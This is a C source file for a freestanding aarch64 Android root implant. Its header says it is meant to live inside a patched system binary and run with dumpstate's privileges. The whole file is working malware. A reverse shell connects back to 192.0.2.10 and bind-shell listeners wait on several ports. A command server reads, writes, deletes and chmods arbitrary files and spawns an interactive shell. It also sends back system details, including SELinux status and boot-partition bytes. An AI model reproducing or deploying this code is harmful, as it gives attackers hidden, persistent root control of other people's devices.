/* Tiny freestanding root command server for the dumpstate SELinux domain.
 * No libc: raw aarch64 syscalls only, so it fits inside a patched system
 * binary and runs with dumpstate's capabilities (dac_override, netdomain). */
typedef unsigned char u8;
typedef unsigned short u16;
typedef unsigned int u32;
typedef unsigned long u64;
typedef long s64;

#define AT_FDCWD (-100)
#define O_RDONLY 0
#define O_WRONLY 1
#define O_CREAT 0100
#define O_TRUNC 01000
#define O_APPEND 02000
#define SIGCHLD 17
#define AF_INET 2
#define SOCK_STREAM 1
#define SOL_SOCKET 1
#define SO_REUSEADDR 2


static inline long sc0(long n) {
    register long x8 asm("x8") = n; register long x0 asm("x0");
    asm volatile("svc 0" : "=r"(x0) : "r"(x8) : "memory"); return x0;
}
static inline long sc1(long n, long a0) {
    register long x8 asm("x8") = n; register long x0 asm("x0") = a0;
    asm volatile("svc 0" : "+r"(x0) : "r"(x8) : "memory"); return x0;
}
static inline long sc2(long n, long a0, long a1) {
    register long x8 asm("x8") = n; register long x0 asm("x0") = a0;
    register long x1 asm("x1") = a1;
    asm volatile("svc 0" : "+r"(x0) : "r"(x1), "r"(x8) : "memory"); return x0;
}
static inline long sc3(long n, long a0, long a1, long a2) {
    register long x8 asm("x8") = n; register long x0 asm("x0") = a0;
    register long x1 asm("x1") = a1, x2 asm("x2") = a2;
    asm volatile("svc 0" : "+r"(x0) : "r"(x1), "r"(x2), "r"(x8) : "memory"); return x0;
}
static inline long sc4(long n, long a0, long a1, long a2, long a3) {
    register long x8 asm("x8") = n; register long x0 asm("x0") = a0;
    register long x1 asm("x1") = a1, x2 asm("x2") = a2, x3 asm("x3") = a3;
    asm volatile("svc 0" : "+r"(x0) : "r"(x1), "r"(x2), "r"(x3), "r"(x8) : "memory"); return x0;
}
static inline long sc5(long n, long a0, long a1, long a2, long a3, long a4) {
    register long x8 asm("x8") = n; register long x0 asm("x0") = a0;
    register long x1 asm("x1") = a1, x2 asm("x2") = a2, x3 asm("x3") = a3, x4 asm("x4") = a4;
    asm volatile("svc 0" : "+r"(x0) : "r"(x1), "r"(x2), "r"(x3), "r"(x4), "r"(x8) : "memory"); return x0;
}
static inline long sc6(long n, long a0, long a1, long a2, long a3, long a4, long a5) {
    register long x8 asm("x8") = n; register long x0 asm("x0") = a0;
    register long x1 asm("x1") = a1, x2 asm("x2") = a2, x3 asm("x3") = a3, x4 asm("x4") = a4, x5 asm("x5") = a5;
    asm volatile("svc 0" : "+r"(x0) : "r"(x1), "r"(x2), "r"(x3), "r"(x4), "r"(x5), "r"(x8) : "memory"); return x0;
}

#define SYS_exit 93
#define SYS_nanosleep 101
#define SYS_rt_sigaction 134
#define SYS_setsid 157
#define SYS_getpid 172
#define SYS_getuid 174
#define SYS_geteuid 175
#define SYS_getgid 176
#define SYS_gettid 178
#define SYS_socket 198
#define SYS_bind 200
#define SYS_listen 201
#define SYS_accept 202
#define SYS_connect 203
#define SYS_setsockopt 208
#define SYS_clone 220
#define SYS_execve 221
#define SYS_openat 56
#define SYS_close 57
#define SYS_getdents64 61
#define SYS_read 63
#define SYS_write 64
#define SYS_pread64 67
#define SYS_writev 66
#define SYS_dup3 24
#define SYS_unlinkat 35
#define SYS_fchmodat 53

static void *memset(void *d, int c, u64 n) { u8 *p = (u8 *)d; while (n--) *p++ = (u8)c; return d; }
static void *memcpy(void *d, const void *s, u64 n) { u8 *a = (u8 *)d; const u8 *b = (const u8 *)s; while (n--) *a++ = *b++; return d; }
static u64 strlen(const char *s) { u64 n = 0; while (s[n]) n++; return n; }
static int strcmp(const char *a, const char *b) { while (*a && *a == *b) { a++; b++; } return (u8)*a - (u8)*b; }
static int strncmp(const char *a, const char *b, u64 n) { while (n && *a && *a == *b) { a++; b++; n--; } return n ? (u8)*a - (u8)*b : 0; }
static int seq(const char *a, const char *b) { return strcmp(a,b) == 0; }
static char *strchr(const char *s, int c) { while (*s) { if (*s == (char)c) return (char *)s; s++; } return c ? 0 : (char *)s; }

static char g_path[512];
static char g_line[2048];
static unsigned char g_buf[65536];
static char g_out[4096];

static void send_all(int fd, const char *s, u64 n) {
    while (n) { long w = sc3(SYS_write, fd, (long)s, (long)n); if (w <= 0) return; s += w; n -= (u64)w; }
}
static void wline(int fd, const char *s) { send_all(fd, s, strlen(s)); }
static void wnum(int fd, long v) {
    char t[32]; int n = 0; unsigned long u;
    if (v < 0) { wline(fd, "-"); u = (unsigned long)(-v); } else u = (unsigned long)v;
    if (!u) { wline(fd, "0"); return; }
    while (u && n < 31) { t[n++] = (char)('0' + (u % 10)); u /= 10; }
    while (n) send_all(fd, &t[--n], 1);
}
static void whex(int fd, const unsigned char *d, int n) {
    static const char h[] = "0123456789abcdef";
    wline(fd, "HEX:");
    for (int i = 0; i < n; i++) { char b[2]; b[0]=h[d[i]>>4]; b[1]=h[d[i]&15]; send_all(fd, b, 2); }
    wline(fd, "\n");
}
static int hexval(int c) { if (c>='0'&&c<='9') return c-'0'; if (c>='a'&&c<='f') return c-'a'+10; if (c>='A'&&c<='F') return c-'A'+10; return -1; }

static long open_file(const char *path, int flags, int mode) {
    return sc4(SYS_openat, AT_FDCWD, (long)path, flags, mode);
}
static long xfork(void) { return sc5(SYS_clone, SIGCHLD, 0, 0, 0, 0); }
static void ignore_sig(int sig) {
    unsigned long act[3]; act[0] = 1; act[1] = 0; act[2] = 0;
    sc4(SYS_rt_sigaction, sig, (long)act, 0, 8);
}
static void sh_on_fd(int fd) {
    if (fd != 0) sc3(SYS_dup3, fd, 0, 0);
    if (fd != 1) sc3(SYS_dup3, fd, 1, 0);
    if (fd != 2) sc3(SYS_dup3, fd, 2, 0);
    if (fd > 2) sc1(SYS_close, fd);
    char *argv[] = { "/system/bin/sh", "-i", 0 };
    char *envp[] = { "PATH=/system/bin:/vendor/bin:/system/xbin", "HOME=/data/local/tmp", "TERM=dumb", 0 };
    sc3(SYS_execve, (long)"/system/bin/sh", (long)argv, (long)envp);
    wline(2, "EXEC_SHELL_FAILED\n");
    sc1(SYS_exit, 127);
}
static int tcp_socket(void) { return (int)sc2(SYS_socket, AF_INET, SOCK_STREAM); }
static unsigned short bswap16(unsigned short x) { return (unsigned short)((x >> 8) | (x << 8)); }
static int bind_port(int port) {
    int fd = tcp_socket(); if (fd < 0) return -1;
    int one = 1;
    sc5(SYS_setsockopt, fd, SOL_SOCKET, SO_REUSEADDR, (long)&one, 4);
    struct { u16 fam; u16 port; u32 addr; u8 z[8]; } sa;
    memset(&sa, 0, sizeof(sa)); sa.fam = AF_INET; sa.port = bswap16((unsigned short)port); sa.addr = 0;
    if (sc3(SYS_bind, fd, (long)&sa, sizeof(sa)) < 0) { sc1(SYS_close, fd); return -1; }
    if (sc2(SYS_listen, fd, 8) < 0) { sc1(SYS_close, fd); return -1; }
    return fd;
}
static int connect_ip(u32 ip_be, int port) {
    int fd = tcp_socket(); if (fd < 0) return -1;
    struct { u16 fam; u16 port; u32 addr; u8 z[8]; } sa;
    memset(&sa, 0, sizeof(sa)); sa.fam = AF_INET; sa.port = bswap16((unsigned short)port); sa.addr = ip_be;
    if (sc3(SYS_connect, fd, (long)&sa, sizeof(sa)) < 0) { sc1(SYS_close, fd); return -1; }
    return fd;
}

static void rev_shell(void) {
    u32 ip = 0x0A0200C0u; /* 192.0.2.10 in little-endian memory */
    for (int i = 0; i < 60; i++) {
        int fd = connect_ip(ip, 31340);
        if (fd >= 0) { long p = xfork(); if (p == 0) sh_on_fd(fd); sc1(SYS_close, fd); sc1(SYS_exit, 0); }
        unsigned long ts[2]; ts[0] = 0; ts[1] = 200000000UL;
        sc2(SYS_nanosleep, (long)ts, 0);
    }
    sc1(SYS_exit, 0);
}
static void shell_listener(void) {
    int ls = bind_port(31339); if (ls < 0) sc1(SYS_exit, 1);
    for (;;) {
        long fd = sc3(SYS_accept, ls, 0, 0);
        if (fd < 0) { unsigned long ts[2]; ts[0]=0; ts[1]=10000000UL; sc2(SYS_nanosleep,(long)ts,0); continue; }
        long p = xfork();
        if (p == 0) { sc1(SYS_close, ls); sh_on_fd((int)fd); }
        sc1(SYS_close, (long)fd);
    }
}

static int read_line(int fd, char *buf, int cap) {
    int n = 0;
    while (n < cap - 1) {
        char c; long r = sc3(SYS_read, fd, (long)&c, 1);
        if (r <= 0) break;
        if (c == '\n') break;
        if (c != '\r') buf[n++] = c;
    }
    buf[n] = 0; return n;
}
static void send_file(int fd, const char *path, const char *tag) {
    int f = (int)open_file(path, O_RDONLY, 0);
    if (f < 0) {
        wline(fd, tag); wline(fd, ": OPENFAIL "); wnum(fd, -1); wline(fd, "\n"); return;
    }
    long n = sc3(SYS_read, f, (long)g_buf, 511); sc1(SYS_close, f);
    if (n < 0) n = 0;
    for (long i = 0; i < n; i++) if (g_buf[i] == '\n' || g_buf[i] == '\r') g_buf[i] = ' ';
    g_buf[n] = 0;
    wline(fd, tag); wline(fd, ": "); send_all(fd, (char *)g_buf, (u64)n); wline(fd, "\n");
}
static void send_proof(int fd) {
    wline(fd, "ROOTSHD_CONNECTED uid="); wnum(fd, sc0(SYS_getuid)); wline(fd, " euid="); wnum(fd, sc0(SYS_geteuid));
    wline(fd, " pid="); wnum(fd, sc0(SYS_getpid)); wline(fd, "\n");
    send_file(fd, "/proc/self/attr/current", "CTX");
    send_file(fd, "/proc/sys/kernel/printk", "PRINTK");
    send_file(fd, "/proc/sys/kernel/panic_on_warn", "PANICWARN");
    send_file(fd, "/sys/fs/selinux/enforce", "ENFORCE");
    int bf = (int)open_file("/dev/block/by-name/boot", O_RDONLY, 0);
    if (bf < 0) { wline(fd, "BOOTHEX: OPENFAIL\n"); return; }
    long n = sc3(SYS_read, bf, (long)g_buf, 32); sc1(SYS_close, bf);
    if (n <= 0) { wline(fd, "BOOTHEX: READFAIL\n"); return; }
    wline(fd, "BOOTHEX: "); whex(fd, g_buf, (int)n);
}
static void serve(int fd) {
    send_proof(fd);
    for (;;) {
        int n = read_line(fd, g_line, sizeof(g_line));
        if (n <= 0) break;
        if (seq(g_line, "ID")) {
            wline(fd, "ID: uid="); wnum(fd, sc0(SYS_getuid)); wline(fd, " euid="); wnum(fd, sc0(SYS_geteuid));
            wline(fd, " gid="); wnum(fd, sc0(SYS_getgid)); wline(fd, " pid="); wnum(fd, sc0(SYS_getpid)); wline(fd, "\n");
        } else if (!strncmp(g_line, "READ ", 5)) {
            char *p = g_line + 5; int i = 0;
            while (*p && *p != ' ' && i < 511) g_path[i++] = *p++;
            g_path[i] = 0;
            unsigned long long off = 0, len = 4096;
            if (*p == ' ') { p++; while (*p >= '0' && *p <= '9') { off = off*10 + (unsigned)(*p - '0'); p++; } }
            if (*p == ' ') { p++; len = 0; while (*p >= '0' && *p <= '9') { len = len*10 + (unsigned)(*p - '0'); p++; } }
            if (len > sizeof(g_buf)) len = sizeof(g_buf);
            int f = (int)open_file(g_path, O_RDONLY, 0);
            if (f < 0) { wline(fd, "ERR OPEN\n"); }
            else {
                long r = (long)sc4(SYS_pread64, f, (long)g_buf, (long)len, (long)off); sc1(SYS_close, f);
                if (r < 0) wline(fd, "ERR READ\n");
                else { wline(fd, "LEN "); wnum(fd, r); wline(fd, "\n"); whex(fd, g_buf, (int)r); }
            }
        } else if (!strncmp(g_line, "WRITE ", 6)) {
            char *p = g_line + 6; char *sp = strchr(p, ' ');
            if (sp) {
                *sp++ = 0;
                int bl = 0; char *h = sp;
                while (h[0] && h[1]) { int a = hexval((u8)h[0]), b = hexval((u8)h[1]); if (a < 0 || b < 0) break; g_buf[bl++] = (u8)((a<<4)|b); h += 2; }
                int f = (int)open_file(p, O_WRONLY|O_CREAT|O_TRUNC, 0644);
                if (f < 0) { wline(fd, "ERR OPEN\n"); }
                else { long w = sc3(SYS_write, f, (long)g_buf, bl); sc1(SYS_close, f); wline(fd, "WROTE "); wnum(fd, w); wline(fd, "\n"); }
            }
        } else if (!strncmp(g_line, "LS ", 3)) {
            int f = (int)open_file(g_line + 3, O_RDONLY, 0);
            if (f < 0) { wline(fd, "ERR OPENDIR\n"); continue; }
            wline(fd, "LS:");
            for (;;) {
                long n = sc3(SYS_getdents64, f, (long)g_buf, sizeof(g_buf));
                if (n <= 0) break;
                long pos = 0;
                while (pos < n) {
                    u8 *ent = g_buf + pos;
                    u16 reclen = *(u16 *)(ent + 16);
                    char *name = (char *)(ent + 19);
                    if (!seq(name, ".") && !seq(name, "..")) { wline(fd, " "); wline(fd, name); }
                    pos += reclen;
                }
            }
            sc1(SYS_close, f); wline(fd, "\n");
        } else if (!strcmp(g_line, "SHELL")) {
            long p = xfork();
            if (p == 0) { sh_on_fd(fd); }
            return;
        } else if (!strncmp(g_line, "UNLINK ", 7)) {
            long r = sc3(SYS_unlinkat, AT_FDCWD, (long)(g_line + 7), 0);
            wline(fd, "UNLINK "); wnum(fd, r); wline(fd, "\n");
        } else if (!strncmp(g_line, "CHMOD ", 6)) {
            char *p = g_line + 6; char *sp = strchr(p, ' ');
            if (sp) {
                *sp++ = 0; unsigned mode = 0;
                while (*sp >= '0' && *sp <= '7') { mode = (mode << 3) | (unsigned)(*sp - '0'); sp++; }
                long r = sc4(SYS_fchmodat, AT_FDCWD, (long)p, (long)mode, 0);
                wline(fd, "CHMOD "); wnum(fd, r); wline(fd, "\n");
            }
        } else {
            wline(fd, "UNKNOWN\n");
        }
    }
}
static void connect_host(void) {
    u32 ip = 0x0A0200C0u;
    int c = connect_ip(ip, 31338);
    if (c >= 0) { serve(c); sc1(SYS_close, c); }
}

void start_c(void) {
    ignore_sig(SIGCHLD); ignore_sig(13); ignore_sig(1); ignore_sig(15);
    sc0(SYS_setsid);
    long p = xfork();
    if (p == 0) rev_shell();
    p = xfork();
    if (p == 0) shell_listener();
    int ls = bind_port(31337);
    connect_host();
    if (ls < 0) { for (;;) { unsigned long ts[2]; ts[0]=1; ts[1]=0; sc2(SYS_nanosleep,(long)ts,0); } }
    for (;;) {
        long fd = sc3(SYS_accept, ls, 0, 0);
        if (fd < 0) { unsigned long ts[2]; ts[0]=0; ts[1]=10000000UL; sc2(SYS_nanosleep,(long)ts,0); continue; }
        p = xfork();
        if (p == 0) { serve((int)fd); sc1(SYS_exit, 0); }
        sc1(SYS_close, fd);
    }
}

__attribute__((naked)) void _start(void) {
    asm volatile("mov x0, sp\n bl start_c\n mov x0, #0\n mov x8, #93\n svc 0\n");
}
